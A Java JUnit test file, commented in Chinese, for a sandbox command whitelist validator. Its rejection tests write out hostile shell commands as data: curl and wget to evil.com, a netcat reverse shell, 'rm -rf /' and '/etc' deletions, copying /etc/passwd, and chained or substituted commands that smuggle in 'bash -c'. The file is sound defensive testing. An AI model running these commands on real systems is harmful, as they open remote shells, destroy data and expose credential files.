package io.github.xjwdsg.config;

import org.junit.jupiter.api.Test;

import static org.junit.jupiter.api.Assertions.*;

/**
 * CommandWhitelistValidator 单元测试（沙箱命令白名单核心校验逻辑）。
 * 覆盖：合法命令放行、危险工具拦截、命令替换拦截、
 * 多命令绕过（P0-11）、解释器 -c 拦截、rm/cp 路径约束。
 */
class CommandWhitelistValidatorTest {

    private final CommandWhitelistValidator validator = new CommandWhitelistValidator();

    // ── 合法命令 ✅ ─────────────────────────────────────────

    @Test
    void allowedSimpleCommands_shouldPass() {
        assertTrue(validator.isCommandSafe("git status"));
        assertTrue(validator.isCommandSafe("python3 test.py"));
        assertTrue(validator.isCommandSafe("mvn test"));
        assertTrue(validator.isCommandSafe("ls -la"));
    }

    @Test
    void interpreterRunScript_shouldPass() {
        // 解释器运行脚本文件（无 -c）是合法用途
        assertTrue(validator.isCommandSafe("python3 /workspace/test.py"));
        assertTrue(validator.isCommandSafe("bash /workspace/script.sh"));
    }

    @Test
    void fileOpInsideWorkspace_shouldPass() {
        assertTrue(validator.isCommandSafe("rm /workspace/tmp/x"));
        assertTrue(validator.isCommandSafe("mv /workspace/a /workspace/b"));
    }

    // ── 危险工具 ❌ ─────────────────────────────────────────

    @Test
    void dangerousTools_shouldReject() {
        assertFalse(validator.isCommandSafe("curl http://evil.com"));
        assertFalse(validator.isCommandSafe("wget http://evil.com"));
        assertFalse(validator.isCommandSafe("sudo rm -rf /"));
        assertFalse(validator.isCommandSafe("nc -e /bin/sh 1.2.3.4 4444"));
    }

    // ── 命令替换 ───────────────────────────────────────────

    @Test
    void commandSubstitution_shouldReject() {
        assertFalse(validator.isCommandSafe("cat x; $(curl http://evil.com)"));
        assertFalse(validator.isCommandSafe("cat `id`"));
    }

    // ── 多命令绕过（P0-11 核心场景）─────────────────────────

    @Test
    void multiCommand_bypass_shouldReject() {
        // 旧实现只校验第一个命令：cat 在白名单 → 放行 → 分号后 bash 执行
        // 新实现拆分全部子命令，必须拒绝
        assertFalse(validator.isCommandSafe("cat readme.md; bash -c 'evil'"));
        assertFalse(validator.isCommandSafe("ls && python3 -c 'import os'"));
        assertFalse(validator.isCommandSafe("grep x file | sh -c 'evil'"));
    }

    // ── 解释器 -c/-e 直接执行 ──────────────────────────────

    @Test
    void interpreterExecFlag_shouldReject() {
        assertFalse(validator.isCommandSafe("python3 -c 'import os; os.system(\"id\")'"));
        assertFalse(validator.isCommandSafe("node -e 'console.log(1)'"));
        assertFalse(validator.isCommandSafe("bash -c 'evil'"));
    }

    // ── 危险文件操作（rm/cp 路径约束）──────────────────────

    @Test
    void dangerousFileOp_shouldReject() {
        assertFalse(validator.isCommandSafe("rm -rf /etc"));
        assertFalse(validator.isCommandSafe("rm -rf ../../etc"));
        assertFalse(validator.isCommandSafe("cp /etc/passwd /workspace/x"));
        assertFalse(validator.isCommandSafe("rm -rf /*"));
    }

    // ── 空/空白输入 ────────────────────────────────────────

    @Test
    void blankCommand_shouldReject() {
        assertFalse(validator.isCommandSafe(null));
        assertFalse(validator.isCommandSafe(""));
        assertFalse(validator.isCommandSafe("   "));
    }
}